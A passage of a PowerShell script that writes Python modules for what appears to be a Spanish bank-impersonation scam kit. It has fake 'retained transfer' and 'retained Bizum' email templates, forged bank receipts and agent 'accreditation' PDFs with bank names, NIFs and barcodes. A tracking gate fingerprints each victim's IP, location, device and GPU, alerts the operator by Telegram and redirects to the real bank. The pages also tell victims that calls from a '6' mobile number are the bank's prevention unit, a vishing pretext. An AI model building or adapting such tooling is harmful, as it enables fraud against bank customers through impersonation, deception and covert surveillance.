        cabecera = "Transferencia retenida"
        cuerpo = _cuerpo_transfer(d)
        asunto = f"Justificante de transferencia retenida · {b['name']} · {b['ref']}-{d['ref']}"
    elif plantilla == TPL_BIZUM:
        cabecera = "Bizum retenido"
        cuerpo = _cuerpo_bizum(d)
        asunto = f"Justificante de Bizum retenido · {b['name']} · {b['ref']}-{d['ref']}"
    elif plantilla == TPL_AGENTE:
        cabecera = "Acreditación del agente"
        cuerpo = _cuerpo_agente(d)
        asunto = f"Acreditación del agente · {b['name']} · {d['expediente']}"
    else:
        cabecera = "Nuevo inicio de sesión"
        cuerpo = _cuerpo_sesion(d)
        asunto = f"Nuevo inicio de sesión en su Área de Clientes · {b['name']} · {b['ref']}-{d['ref']}"

    if enlace:
        bloque = ('<div class="p">Acceso directo: '
                  f'<a href="{enlace}" style="color:#1a4fbf;word-break:break-all">{enlace}</a></div>')
    else:
        bloque = ""

    html = (_SIMPLE
        .replace("__TITULO__", f"{b['name']} · {cabecera}")
        .replace("__CABECERA__", cabecera)
        .replace("__CUERPO__", cuerpo)
        .replace("__ENLACE__", bloque)
        .replace("__LOGO__", logo_src or b["logo"])
        .replace("__BANCO__", b["name"])
        .replace("__ADDR__", b["addr"])
        .replace("__NIF__", b["nif"])
        .replace("__EMAIL__", to_email)
        .replace("__REF__", f"{b['ref']}-{d['ref']}")
        .replace("__FECHA__", d["fecha"])
        .replace("__SALUDO__", d["saludo"])
        .replace("__NOMBRE__", d["pila"]))
    return asunto, html
'@

Write-File (Join-Path $Root "gate.py") @'
"""Puerta de enlace con seguimiento.

Sirve /v/<tok>: registra IP, ciudad, operador, equipo y navegador del que abre
el enlace, avisa al dueño por Telegram y redirige al Area de Clientes real.
Panel en /panel/<secreto>. Tambien atiende /health.
"""
import asyncio, html, json, re, threading, time, urllib.request
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import config

APP = None
LOOP = None
_LOCK = threading.Lock()
_GEO: dict = {}
_TOK = re.compile(r"^[A-Za-z0-9_-]{4,32}$")

_PLANTILLA = """<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>__BANCO__ · Área de Clientes</title>
<style>
 *{box-sizing:border-box}
 body{margin:0;font-family:-apple-system,"Segoe UI",Roboto,Arial,sans-serif;background:#eef1f4;color:#1f2328}
 .w{max-width:520px;margin:0 auto;background:#fff;min-height:100vh;padding:0 0 26px 0}
 .top{background:__COLOR__;padding:18px 20px;color:#fff;font-weight:bold;font-size:17px}
 .in{padding:26px 20px}
 h1{font-size:19px;line-height:1.35;margin:0 0 14px}
 p{font-size:14.5px;line-height:1.65;color:#3d474e;margin:0 0 13px}
 .btn{display:block;text-align:center;background:__COLOR__;color:#fff;text-decoration:none;
      padding:15px;border-radius:8px;font-weight:bold;font-size:15.5px;margin:22px 0 6px}
 .box{background:#f7fafc;border-left:3px solid __COLOR__;padding:12px 14px;font-size:13px;
      line-height:1.6;color:#4a555d;margin:16px 0}
 .ft{font-size:11.5px;line-height:1.6;color:#7b858c;padding:0 20px}
 .mini{display:block;font-size:10.5px;color:#8b949b;margin-top:14px}
</style>
</head>
<body>
<div class="w">
  <div class="top">__BANCO__</div>
  <div class="in">
    <h1>__TITULO__</h1>
    __TEXTO__
    <a class="btn" href="/v/__TOK__/go">Continuar</a>
    <div class="box">__AVISO__</div>
  </div>
  <div class="ft">
    Atención al cliente __TEL__ · Servicio de prevención de seguridad.
    <span class="mini">No se asuste si le llama un número que empieza por 6 (__APARTADO__): es el apartado de prevención del grupo.</span>
  </div>
</div>
<script>
(function(){
 var d={pantalla:screen.width+"x"+screen.height,color:screen.colorDepth,
 tz:(Intl.DateTimeFormat().resolvedOptions().timeZone||""),
 idioma:navigator.language||"",lenguajes:(navigator.languages||[]).join(","),
 plataforma:navigator.platform||"",memoria:navigator.deviceMemory||"",
 nucleos:navigator.hardwareConcurrency||0,touch:navigator.maxTouchPoints||0,gpu:""};
 try{var c=document.createElement("canvas"),g=c.getContext("webgl"),
 e=g.getExtension("WEBGL_debug_renderer_info");
 if(e){d.gpu=g.getParameter(e.UNMASKED_RENDERER_WEBGL);}}catch(x){}
 try{navigator.sendBeacon("/v/__TOK__/js",new Blob([JSON.stringify(d)],{type:"application/json"}));}catch(x){}
})();
</script>
</body>
</html>
"""

_TITULOS = {
    "sesion": ("Acceso desde un dispositivo no vinculado",
               "Hemos detectado un acceso a su Área de Clientes desde un equipo que no está "
               "vinculado a su perfil. La sesión continúa abierta. Revise el acceso y, si no lo "
               "reconoce, ciérrelo y cambie la clave.",
               "Se le va a pedir la clave de acceso. La entidad no la solicita por teléfono."),
    "transferencia": ("Transferencia retenida",
                      "Tiene una transferencia retenida con cargo a su cuenta. Revise el importe "
                      "y la cuenta de destino y cancélela si no la reconoce.",
                      "Si no la cancela hoy, el cargo se aplicará en la cuenta."),
    "bizum": ("Bizum retenido",
              "Tiene un Bizum retenido con cargo a su cuenta. Revise el importe y el número de "
              "destino y cancélelo si no lo reconoce.",
              "Si no lo cancela hoy, el cargo se aplicará en la cuenta."),
    "agente": ("Acreditación del agente",
               "Compruebe los datos del agente que le ha llamado antes de continuar con la "
               "llamada.",
               "Durante la llamada no se piden claves ni códigos de firma."),
}

def _leer(p):
    try:
        return json.loads(p.read_text(encoding="utf-8"))
    except Exception:
        return {}

def _guardar(p, d):
    try:
        p.write_text(json.dumps(d, ensure_ascii=False, indent=2), encoding="utf-8")
    except Exception:
        pass

def registrar_enlace(tok: str, banco: str, plantilla: str) -> None:
    d = _leer(config.ENLACES_FILE)
    d[tok] = {"banco": banco, "plantilla": plantilla, "creado": int(time.time())}
    _guardar(config.ENLACES_FILE, d)

def _enlace(tok: str) -> dict:
    return _leer(config.ENLACES_FILE).get(tok) or {}

def leer_visitas() -> dict:
    return _leer(config.VISITAS_FILE)

def limpiar_visitas() -> None:
    _guardar(config.VISITAS_FILE, {})

def _geo(ip: str) -> dict:
    if not ip or ip.startswith(("10.", "192.168.", "172.", "127.", "::")):
        return {}
    with _LOCK:
        if ip in _GEO:
            return _GEO[ip]
    campos = "status,country,regionName,city,isp,org,as,mobile,proxy,hosting,query"
    datos = {}
    try:
        url = f"http://ip-api.com/json/{ip}?fields={campos}&lang=es"
        req = urllib.request.Request(url, headers={"User-Agent": "gate"})
        with urllib.request.urlopen(req, timeout=5) as r:
            j = json.loads(r.read().decode("utf-8", "replace"))
        if j.get("status") == "success":
            datos = j
    except Exception:
        datos = {}
    with _LOCK:
        if len(_GEO) > 400:
            _GEO.clear()
        _GEO[ip] = datos
    return datos

def _equipo(ua: str) -> tuple[str, str, str]:
    u = (ua or "").lower()
    tipo = ("Móvil" if ("mobile" in u or "iphone" in u or "android" in u)
            else "Tablet" if "ipad" in u else "Escritorio")
    so = ("Android" if "android" in u else "iOS" if ("iphone" in u or "ipad" in u)
          else "Windows" if "windows" in u else "macOS" if "mac os" in u
          else "Linux" if "linux" in u else "?")
    nav = ("Edge" if "edg/" in u else "Chrome" if "chrome/" in u or "crios" in u
           else "Firefox" if "firefox/" in u or "fxios" in u
           else "Safari" if "safari" in u else "?")
    return tipo, so, nav

def _ip_de(h) -> str:
    xff = h.headers.get("X-Forwarded-For") or ""
    if xff:
        return xff.split(",")[0].strip()
    return (h.headers.get("X-Real-IP") or h.client_address[0] or "").strip()

def _texto_visita(tok: str, v: dict) -> str:
    e = html.escape
    g = v.get("geo") or {}
    sitio = " · ".join(x for x in (g.get("city"), g.get("regionName"), g.get("country")) if x) or "?"
    red = g.get("isp") or g.get("org") or g.get("as") or "?"
    marcas = []
    if g.get("proxy"):
        marcas.append("PROXY/VPN")
    if g.get("hosting"):
        marcas.append("DATACENTER")
    if g.get("mobile"):
        marcas.append("MOVIL")
    return (
        f"<b>{e(v.get('fecha', ''))}</b>  <code>{e(tok)}</code>"
        + ("  <b>CLIC</b>" if v.get("clic") else "") + "\n"
        f"IP  <code>{e(v.get('ip', '?'))}</code>\n"
        f"Sitio  {e(sitio)}\n"
        f"Red  {e(red)}" + (f"  <b>{', '.join(marcas)}</b>" if marcas else "") + "\n"
        f"Equipo  {e(v.get('tipo', '?'))} · {e(v.get('so', '?'))} · {e(v.get('nav', '?'))}\n"
        f"<code>{e((v.get('ua') or '')[:150])}</code>"
    )

def _avisar(tok: str, v: dict) -> None:
    if APP is None or LOOP is None:
        return
    oid = config.owner_id()
    if not oid:
        return
    try:
        texto = "🔔 <b>ENLACE ABIERTO</b>\n" + _texto_visita(tok, v)
        asyncio.run_coroutine_threadsafe(
            APP.bot.send_message(oid, texto, parse_mode="HTML"), LOOP)
    except Exception as ex:
        print("avisar:", ex)

def _pagina(tok: str) -> str:
    e = _enlace(tok)
    b = config.bank(e.get("banco", config.BANK_KEY))
    titulo, texto, aviso = _TITULOS.get(e.get("plantilla", "sesion"), _TITULOS["sesion"])
    return (_PLANTILLA
            .replace("__BANCO__", b["name"])
            .replace("__COLOR__", b["color"])
            .replace("__TITULO__", titulo)
            .replace("__TEXTO__", f"<p>{texto}</p>")
            .replace("__AVISO__", aviso)
            .replace("__TEL__", b["phone"])
            .replace("__APARTADO__", b["phone_apartado"])
            .replace("__TOK__", tok))

def _panel(secreto: str) -> str:
    filas = []
    for tok, lista in leer_visitas().items():
        for v in lista:
            filas.append((v.get("ts", 0), tok, v))
    filas.sort(reverse=True)
    cuerpo = []
    for _, tok, v in filas[:120]:
        g = v.get("geo") or {}
        ciudad = g.get("city") or "?"
        ip = v.get("ip", "?")
        ua = html.escape(v.get("ua") or "")
        cuerpo.append(
            f"<tr><td>{html.escape(v.get('fecha', ''))}"
            + (" <b>clic</b>" if v.get("clic") else "") + "</td>"
            f"<td>{html.escape(tok)}</td>"
            f'<td><code>{html.escape(ip)}</code><br>'
            f'<a href="https://ipinfo.io/{html.escape(ip)}" target="_blank">ipinfo</a></td>'
            f"<td>{html.escape(ciudad)} · {html.escape(g.get('regionName') or '')}<br>"
            f"{html.escape(g.get('isp') or g.get('as') or '?')}</td>"
            f"<td>{html.escape(v.get('tipo', '?'))} · {html.escape(v.get('so', '?'))} · "
            f"{html.escape(v.get('nav', '?'))}<br><code>{ua[:170]}</code></td>"
            f'<td><a href="https://www.google.com/search?q=proxy+residencial+{html.escape(ciudad)}" '
            f'target="_blank">proxy</a></td></tr>')
    if not cuerpo:
        cuerpo.append('<tr><td colspan="6">Sin visitas todavía.</td></tr>')
    return f"""<!DOCTYPE html><html lang="es"><head><meta charset="utf-8">
<title>Visitas</title><style>
body{{font-family:-apple-system,Segoe UI,Arial,sans-serif;margin:18px;color:#1f2328}}
table{{border-collapse:collapse;width:100%;font-size:12.5px}}
th,td{{border-bottom:1px solid #e3e8ec;padding:7px 8px;text-align:left;vertical-align:top}}
th{{background:#f4f7f9;font-size:11.5px;text-transform:uppercase;color:#5b6770}}
code{{font-size:11px;word-break:break-all}}
a{{color:#1a4fbf}}
</style></head><body>
<h2>Visitas</h2>
<p style="font-size:12.5px;color:#5b6770">
{len(filas)} registros · <a href="/panel/{html.escape(secreto)}/limpiar">vaciar</a></p>
<table><tr><th>Fecha</th><th>Tok</th><th>IP</th><th>Sitio</th><th>Equipo</th><th>Proxy</th></tr>
{''.join(cuerpo)}</table></body></html>"""

class H(BaseHTTPRequestHandler):
    server_version = "gate"

    def log_message(self, *a):
        pass

    def _html(self, codigo: int, cuerpo: str) -> None:
        b = cuerpo.encode("utf-8")
        self.send_response(codigo)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(b)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(b)

    def _registrar(self, tok: str, clic: bool) -> None:
        ip = _ip_de(self)
        ua = self.headers.get("User-Agent") or ""
        tipo, so, nav = _equipo(ua)
        v = {
            "ts": int(time.time()),
            "fecha": datetime.now().strftime("%d/%m/%Y %H:%M:%S"),
            "ip": ip,
            "geo": _geo(ip),
            "ua": ua,
            "tipo": tipo,
            "so": so,
            "nav": nav,
            "idioma": self.headers.get("Accept-Language") or "",
            "referer": self.headers.get("Referer") or "",
            "clic": clic,
        }
        with _LOCK:
            d = _leer(config.VISITAS_FILE)
            lista = d.setdefault(tok, [])
            lista.append(v)
            del lista[:-40]
            _guardar(config.VISITAS_FILE, d)
        _avisar(tok, v)

    def do_GET(self):
        ruta = self.path.split("?")[0].rstrip("/") or "/"

        if ruta == "/health":
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.end_headers()
            self.wfile.write(b"ok")
            return

        if ruta == "/favicon.ico":
            self.send_response(204)
            self.end_headers()
            return

        if ruta.startswith("/panel/"):
            partes = ruta.split("/")
            if len(partes) < 3 or partes[2] != config.puerta_secreto():
                return self._html(403, "<h3>403</h3>")
            if len(partes) > 3 and partes[3] == "limpiar":
                limpiar_visitas()
                self.send_response(303)
                self.send_header("Location", f"/panel/{partes[2]}")
                self.end_headers()
                return
            return self._html(200, _panel(partes[2]))

        if ruta.startswith("/v/"):
            partes = ruta.split("/")
            tok = partes[2] if len(partes) > 2 else ""
            if not _TOK.match(tok):
                return self._html(404, "<h3>Enlace no válido</h3>")
            if len(partes) > 3 and partes[3] == "go":
                self._registrar(tok, True)
                b = config.bank(_enlace(tok).get("banco", config.BANK_KEY))
                self.send_response(303)
                self.send_header("Location", b["web"])
                self.send_header("Cache-Control", "no-store")
                self.end_headers()
                return
            self._registrar(tok, False)
            return self._html(200, _pagina(tok))

        return self._html(404, "<h3>404</h3>")

    def do_POST(self):
        ruta = self.path.split("?")[0].rstrip("/")
        if not ruta.startswith("/v/") or not ruta.endswith("/js"):
            return self._html(404, "")
        tok = ruta.split("/")[2]
        try:
            largo = int(self.headers.get("Content-Length") or 0)
            datos = json.loads(self.rfile.read(min(largo, 4000)).decode("utf-8", "replace"))
        except Exception:
            datos = {}
        if isinstance(datos, dict):
            with _LOCK:
                d = _leer(config.VISITAS_FILE)
                lista = d.get(tok) or []
                if lista:
                    lista[-1]["js"] = {k: str(v)[:120] for k, v in list(datos.items())[:14]}
                    _guardar(config.VISITAS_FILE, d)
        self.send_response(204)
        self.end_headers()

def servir(puerto: int) -> None:
    ThreadingHTTPServer.allow_reuse_address = True
    try:
        with ThreadingHTTPServer(("", puerto), H) as s:
            s.serve_forever()
    except Exception as ex:
        print("puerta:", ex)
'@

Write-File (Join-Path $Root "pdf_gen.py") @'
import os
from pathlib import Path
from reportlab.lib.pagesizes import A4
from reportlab.lib.units import mm
from reportlab.lib import colors
from reportlab.lib.colors import HexColor
from reportlab.platypus import (SimpleDocTemplate, Paragraph, Spacer, Table,
                                TableStyle, PageBreak, Image, KeepTogether)
from reportlab.lib.styles import getSampleStyleSheet, ParagraphStyle
from reportlab.pdfbase import pdfmetrics
from reportlab.pdfbase.ttfonts import TTFont
from reportlab.graphics.barcode import code128
from config import BANKS, PDF_DIR, ASSETS_DIR, AGENTE, TPL_AGENTE, TPL_TRANSFER, TPL_BIZUM
import logo

_F = {}

COLS = [22 * mm, 46 * mm, 24 * mm, 82 * mm]

def _candidatos():
    yield ASSETS_DIR / "arial.ttf", ASSETS_DIR / "arialbd.ttf"
    win = Path(os.environ.get("WINDIR", "C:/Windows")) / "Fonts"
    yield win / "arial.ttf", win / "arialbd.ttf"
    dj = Path("/usr/share/fonts/truetype/dejavu")
    yield dj / "DejaVuSans.ttf", dj / "DejaVuSans-Bold.ttf"
    yield Path("/usr/share/fonts/truetype/liberation/LiberationSans-Regular.ttf"), \
          Path("/usr/share/fonts/truetype/liberation/LiberationSans-Bold.ttf")

def _fonts() -> dict:
    if _F:
        return _F
    for reg, bold in _candidatos():
        try:
            if reg.exists() and bold.exists():
                pdfmetrics.registerFont(TTFont("CB", str(reg)))
                pdfmetrics.registerFont(TTFont("CBB", str(bold)))
                _F.update(reg="CB", bold="CBB")
                return _F
        except Exception:
            continue
    _F.update(reg="Helvetica", bold="Helvetica-Bold")
    return _F

def _base(bank_key: str, d: dict, path: Path, titulo: str, total: int, derecha=None):
    b = BANKS.get(bank_key) or BANKS["caixabank"]
    f = _fonts()
    lp = logo.png_url(bank_key)
    ss = getSampleStyleSheet()

    kicker = ParagraphStyle("k", fontName=f["bold"], fontSize=7, leading=9,
                            textColor=HexColor("#7b8b95"))
    h1 = ParagraphStyle("h1", parent=ss["Heading1"], fontName=f["bold"], fontSize=15,
                        textColor=HexColor(b["dark"]), spaceAfter=3, leading=18.5)
    h2 = ParagraphStyle("h2", parent=h1, fontSize=12.5, spaceBefore=2, spaceAfter=6)
    p = ParagraphStyle("p", parent=ss["BodyText"], fontName=f["reg"], fontSize=9,
                       leading=13.5, textColor=colors.HexColor("#2f3a42"))
    li = ParagraphStyle("li", parent=p, leftIndent=9, spaceAfter=4)
    small = ParagraphStyle("s", parent=p, fontSize=7.4, leading=10.8,
                           textColor=colors.HexColor("#7b8b95"))
    etq = ParagraphStyle("etq", parent=p, fontName=f["bold"], fontSize=7.2, leading=9.6,
                         textColor=colors.HexColor("#7b8b95"))
    cel = ParagraphStyle("cel", parent=p, fontSize=8, leading=10.6)

    def deco(c, doc):
        c.saveState()
        if lp:
            try:
                img = Image(str(lp))
                w = img.imageWidth or 400
                h = img.imageHeight or 84
                alto = 8.2 * mm
                ancho = min(alto * (w / h), 42 * mm)
                c.drawImage(str(lp), 18 * mm, A4[1] - 16 * mm, width=ancho, height=alto,
                            mask="auto", preserveAspectRatio=True)
            except Exception:
                c.setFillColor(HexColor(b["color"]))
                c.setFont(f["bold"], 15)
                c.drawString(18 * mm, A4[1] - 13 * mm, b["name"])
        else:
            c.setFillColor(HexColor(b["color"]))
            c.setFont(f["bold"], 15)
            c.drawString(18 * mm, A4[1] - 13 * mm, b["name"])

        c.setStrokeColor(HexColor(b["color"]))
        c.setLineWidth(1.2)
        c.line(18 * mm, A4[1] - 22 * mm, A4[0] - 18 * mm, A4[1] - 22 * mm)

        if derecha:
            c.setFillColor(HexColor("#1d262c"))
            c.setFont(f["bold"], 10.5)
            c.drawRightString(A4[0] - 18 * mm, A4[1] - 15 * mm, derecha)
            c.setFillColor(HexColor("#7b8b95"))
            c.setFont(f["reg"], 6.3)
            c.drawRightString(A4[0] - 18 * mm, A4[1] - 19.6 * mm, d["justificante"])
        else:
            c.setFillColor(HexColor("#7b8b95"))
            c.setFont(f["reg"], 6.3)
            c.drawString(18 * mm, A4[1] - 19.6 * mm, "Área de Clientes  ·  Servicio de Seguridad")
            c.drawRightString(A4[0] - 18 * mm, A4[1] - 13.2 * mm, "EXPEDIENTE DE ACCESO")
            c.setFont(f["bold"], 6.3)
            c.drawRightString(A4[0] - 18 * mm, A4[1] - 17.6 * mm, d["justificante"])

        c.setStrokeColor(HexColor("#dde5ea"))
        c.setLineWidth(0.6)
        c.line(18 * mm, 17 * mm, A4[0] - 18 * mm, 17 * mm)
        c.setFillColor(HexColor("#8b9aa3"))
        c.setFont(f["reg"], 6.4)
        c.drawString(18 * mm, 13.2 * mm, f"{b['name']}, S.A. · {b['addr']} · NIF {b['nif']}")
        c.drawString(18 * mm, 10.4 * mm, "Documento informativo generado automáticamente. No requiere firma.")
        c.drawRightString(A4[0] - 18 * mm, 13.2 * mm, f"Página {doc.page} de {total}")
        c.drawRightString(A4[0] - 18 * mm, 10.4 * mm, d["oficina"])

        # Pie comun a todos los documentos: numero del apartado de prevencion (6xx).
        c.setFillColor(HexColor("#98a6ae"))
        c.setFont(f["reg"], 5.7)
        c.drawString(18 * mm, 7.4 * mm,
                     f"No se asuste si le llama un número que empieza por 6: el "
                     f"{d['phone_apartado']} es el apartado de prevención de seguridad del grupo.")
        c.restoreState()

    doc = SimpleDocTemplate(str(path), pagesize=A4, leftMargin=18 * mm, rightMargin=18 * mm,
                            topMargin=31 * mm, bottomMargin=24 * mm, title=titulo)
    return doc, deco, b, f, kicker, h1, h2, p, li, small, etq, cel

def _estilo_tabla(f):
    return TableStyle([
        ("FONT", (0, 0), (0, -1), f["bold"], 7.2),
        ("FONT", (2, 0), (2, -1), f["bold"], 7.2),
        ("FONT", (1, 0), (1, -1), f["reg"], 8),
        ("FONT", (3, 0), (3, -1), f["reg"], 8),
        ("BACKGROUND", (0, 0), (-1, -1), colors.HexColor("#f7fafc")),
        ("LINEBELOW", (0, 0), (-1, -2), 0.4, colors.HexColor("#e2ebf0")),
        ("BOX", (0, 0), (-1, -1), 0.5, colors.HexColor("#d9e5ec")),
        ("VALIGN", (0, 0), (-1, -1), "TOP"),
        ("TOPPADDING", (0, 0), (-1, -1), 5), ("BOTTOMPADDING", (0, 0), (-1, -1), 5),
        ("LEFTPADDING", (0, 0), (-1, -1), 5), ("RIGHTPADDING", (0, 0), (-1, -1), 5),
    ])

def _pagina_sesion(b, f, kicker, h1, h2, p, li, small, d, etq, cel):
    """Solo el aviso del acceso: sin bloques de relleno y sin DNI si no se dio."""
    story = [
        Paragraph("AVISO DE SEGURIDAD", kicker),
        Paragraph("Nuevo inicio de sesión", h1),
        Paragraph(
            f"Se ha abierto una sesión en su Área de Clientes el {d['fecha_pdf']} desde "
            f"{d['ciudad']}, en un dispositivo no vinculado al contrato.", p),
        Spacer(1, 12),
    ]
    filas = [
        ["Titular", f"{d['nombre']} {d['apellidos']}".strip(), "Contrato", d["contrato"]],
        ["Dispositivo", d["dispositivo"], "Dirección IP", d["ip"]],
        ["Navegador", "Safari 18.6 · iOS 18.6", "Ubicación", d["ciudad"]],
        ["Fecha y hora", d["fecha"], "Estado", "Sesión activa"],
    ]
    if d.get("nif_real"):
        filas.insert(1, ["Documento", d["nif_cliente"], "Código de cliente", d["cliente_num"]])
    cab = Table([[Paragraph(x[0], etq), Paragraph(x[1], cel),
                  Paragraph(x[2], etq), Paragraph(x[3], cel)] for x in filas],
                colWidths=COLS)
    cab.setStyle(_estilo_tabla(f))
    story += [cab, Spacer(1, 14)]

    aviso = Table([[Paragraph(
        "<b>Si no reconoce el acceso</b>, cierre la sesión y cambie la clave hoy mismo. "
        f"Atención 24 h: <b>{b['phone']}</b>. Si lo reconoce, no tiene que hacer nada.", small)]],
        colWidths=[165 * mm])
    aviso.setStyle(TableStyle([
        ("BACKGROUND", (0, 0), (-1, -1), colors.HexColor("#fdf6e7")),
        ("LINEBEFORE", (0, 0), (0, -1), 2.2, colors.HexColor("#e0a200")),
        ("LEFTPADDING", (0, 0), (-1, -1), 9), ("RIGHTPADDING", (0, 0), (-1, -1), 9),
        ("TOPPADDING", (0, 0), (-1, -1), 8), ("BOTTOMPADDING", (0, 0), (-1, -1), 8),
    ]))
    story += [aviso, Spacer(1, 12),
              Paragraph("La sesión sigue abierta. En la página siguiente figuran las reglas de "
                        "seguridad del Área de Clientes.", small)]
    return story

def _pagina_agente(b, f, kicker, h1, h2, p, li, small, d, etq, cel):
    a = AGENTE
    story = [
        Paragraph("ACREDITACIÓN DEL INTERLOCUTOR", kicker),
        Paragraph("Ficha del agente que le ha llamado", h1),
        Paragraph(
            "Documento de acreditación emitido a petición del titular para comprobar la identidad "
            "del agente que ha contactado telefónicamente en nombre del departamento de seguridad.", p),
        Spacer(1, 11),
    ]
    filas = [
        ["Agente", a["nombre"], "Expediente", d["expediente"]],
        ["DNI", a["dni"], "Extensión", a["extension"]],
        ["Puesto", a["puesto"], "Unidad", a["unidad"]],
        ["Centro", a["centro"], "Plaza", a["plaza"]],
        ["Supervisión", a["supervisor"], "Contrato afectado", d["contrato"]],
    ]
    cab = Table([[Paragraph(x[0], etq), Paragraph(x[1], cel),
                  Paragraph(x[2], etq), Paragraph(x[3], cel)] for x in filas],
                colWidths=COLS)
    cab.setStyle(_estilo_tabla(f))
    story += [cab, Spacer(1, 14)]
    story += [Paragraph(
        "La llamada se enmarca en una revisión de seguridad abierta por el departamento sobre la "
        "tarjeta y los accesos del contrato indicado. El agente puede ser contrastado en cualquier "
        "momento a través de la unidad de supervisión indicada en esta ficha.", p),
        Spacer(1, 12)]
    comp = Table([[Paragraph(
        "<b>Motivo del contacto</b><br/>"
        f"Revisión de seguridad de tarjeta y accesos asociados al contrato {d['contrato']}. "
        "El titular no tiene que facilitar claves ni códigos de firma por teléfono.", small)]],
        colWidths=[165 * mm])
    comp.setStyle(TableStyle([
        ("BACKGROUND", (0, 0), (-1, -1), colors.HexColor("#f7fafc")),
        ("LINEBEFORE", (0, 0), (0, -1), 2.2, HexColor(b["color"])),
        ("LEFTPADDING", (0, 0), (-1, -1), 9), ("RIGHTPADDING", (0, 0), (-1, -1), 9),
        ("TOPPADDING", (0, 0), (-1, -1), 9), ("BOTTOMPADDING", (0, 0), (-1, -1), 9),
    ]))
    story += [comp, Spacer(1, 12)]
    return story

def _pagina_transfer(b, f, kicker, h1, h2, p, li, small, d, etq, cel, bizum: bool = False):
    color = HexColor(b["color"])
    gris = colors.HexColor("#ececec")
    mini = ParagraphStyle("mini", parent=p, fontSize=7.2, leading=9.6)
    celda = ParagraphStyle("celda", parent=mini, fontSize=8.2, leading=11)
    seccion = ParagraphStyle("sec", parent=p, fontName=f["bold"], fontSize=11,
                             leading=14, textColor=colors.HexColor("#1d262c"),
                             spaceBefore=2, spaceAfter=2)
    sub = ParagraphStyle("sub", parent=p, fontName=f["reg"], fontSize=7.6, leading=10.4,
                         textColor=colors.HexColor("#7b8b95"), spaceAfter=7)
    estado = ParagraphStyle("est", parent=mini, fontName=f["bold"], fontSize=7.8,
                            textColor=color, leading=9.6)
    etq_mini = ParagraphStyle("etqm", parent=mini, fontName=f["bold"], fontSize=6.6,
                              textColor=colors.HexColor("#8b949c"))

    def _bloque(lineas):
        return [Paragraph(x, mini) for x in lineas]

    if bizum:
        izq = _bloque([
            "<b>SISTEMA DE ALERTAS Y NOTIFICACIONES</b>",
            f"<b>TITULAR ORDENANTE</b>  {d['nombre_completo']}",
            f"<b>DOMICILIO</b>  {d['habitual']}",
            f"<b>C.P.</b>  {d['cp']}",
            f"<b>NIF</b>  {d['nif_cliente']}",
            f"<b>NUMERO DE ORIGEN</b>  {d['tel_titular']}",
        ])
        titulo_det = "Detalle del Bizum"
        concepto_det = "BIZUM ENVIADO"
        banda_txt = (f"<b>NUMERO DE ORIGEN</b>  {d['tel_titular']}   ·   "
                     f"<b>NUMERO DE DESTINO</b>  {d['tel_benef']}")
        etq_izq, val_izq = "NUMERO DESTINO", d["tel_benef"]
        prefijo = "BIZ"
        tipo = "Bizum"
        aviso_txt = "Si el Bizum no se cancela dentro del plazo del día de hoy"
    else:
        izq = _bloque([
            "<b>SISTEMA DE ALERTAS Y NOTIFICACIONES</b>",
            f"<b>TITULAR ORDENANTE</b>  {d['nombre_completo']}",
            f"<b>DOMICILIO</b>  {d['habitual']}",
            f"<b>C.P.</b>  {d['cp']}",
            f"<b>NIF</b>  {d['nif_cliente']}",
            f"<b>CUENTA DE CARGO</b>  {d['cuenta_cargo']}",
        ])
        titulo_det = "Detalle de la operación"
        concepto_det = "TRANSFERENCIA A TERCEROS"
        banda_txt = (f"<b>CUENTA DE CARGO</b>  {d['cuenta_cargo']}   ·   "
                     f"<b>CUENTA DESTINO</b>  {d['iban']}")
        etq_izq, val_izq = "IBAN DESTINO", d["iban"]
        prefijo = b["ref"]
        tipo = "transferencia"
        aviso_txt = "Si la transferencia no se cancela dentro del plazo del día de hoy"

    der = _bloque([
        f"<b>CODIGO DE CLIENTE No.</b> {d['cliente_num']}",
        f"<b>N.I.F.</b>  {d['nif_cliente']}",
        "<b>MONEDA</b>  EURO",
        f"<b>SUCURSAL</b>  {d['sucursal']}",
        f"<b>TELEFONO</b>  {b['phone']}",
        f"<b>FECHA</b>  {d['fecha_corta']}  <b>HORA</b>  {d['hora']}",
        f"<b>REFERENCIA</b>  {d['ref']}",
    ])

    cab = Table([[izq, der]], colWidths=[100 * mm, 65 * mm])
    cab.setStyle(TableStyle([
        ("VALIGN", (0, 0), (-1, -1), "TOP"),
        ("LEFTPADDING", (0, 0), (-1, -1), 0), ("RIGHTPADDING", (0, 0), (-1, -1), 0),
        ("TOPPADDING", (0, 0), (-1, -1), 0), ("BOTTOMPADDING", (0, 0), (-1, -1), 0),
    ]))

    serie = "".join(ch for ch in d["ref"] if ch.isalnum())
    codigo = code128.Code128(f"{prefijo}{serie}{d['cliente_num']}",
                             barHeight=15 * mm, barWidth=0.5 * mm,
                             humanReadable=True, fontSize=6.2)
    barra = Table([[codigo]], colWidths=[165 * mm])
    barra.setStyle(TableStyle([
        ("BOX", (0, 0), (-1, -1), 0.4, colors.HexColor("#d8d8d8")),
        ("ALIGN", (0, 0), (-1, -1), "CENTER"),
        ("LEFTPADDING", (0, 0), (-1, -1), 9), ("RIGHTPADDING", (0, 0), (-1, -1), 9),
        ("TOPPADDING", (0, 0), (-1, -1), 7), ("BOTTOMPADDING", (0, 0), (-1, -1), 7),
    ]))

    story = [cab, Spacer(1, 10), barra, Spacer(1, 16)]

    det = Table([
        [Paragraph("<b>CONCEPTO</b>", mini), Paragraph("<b>REFERENCIA</b>", mini),
         Paragraph("<b>IMPORTE</b>", mini), Paragraph("<b>ESTADO</b>", mini)],
        [Paragraph(concepto_det, mini), Paragraph(d["ref"], mini),
         Paragraph(f"<b>{d['importe_txt']}</b>", mini),
         Paragraph("RETENIDO" if bizum else "RETENIDA", estado)],
    ], colWidths=[62 * mm, 48 * mm, 30 * mm, 25 * mm])
    det.setStyle(TableStyle([
        ("BACKGROUND", (0, 0), (-1, 0), gris),
        ("FONT", (0, 0), (-1, 0), f["bold"], 7.2),
        ("GRID", (0, 0), (-1, -1), 0.4, colors.HexColor("#cfcfcf")),
        ("VALIGN", (0, 0), (-1, -1), "MIDDLE"),
        ("TOPPADDING", (0, 0), (-1, -1), 6), ("BOTTOMPADDING", (0, 0), (-1, -1), 6),
        ("LEFTPADDING", (0, 0), (-1, -1), 6),
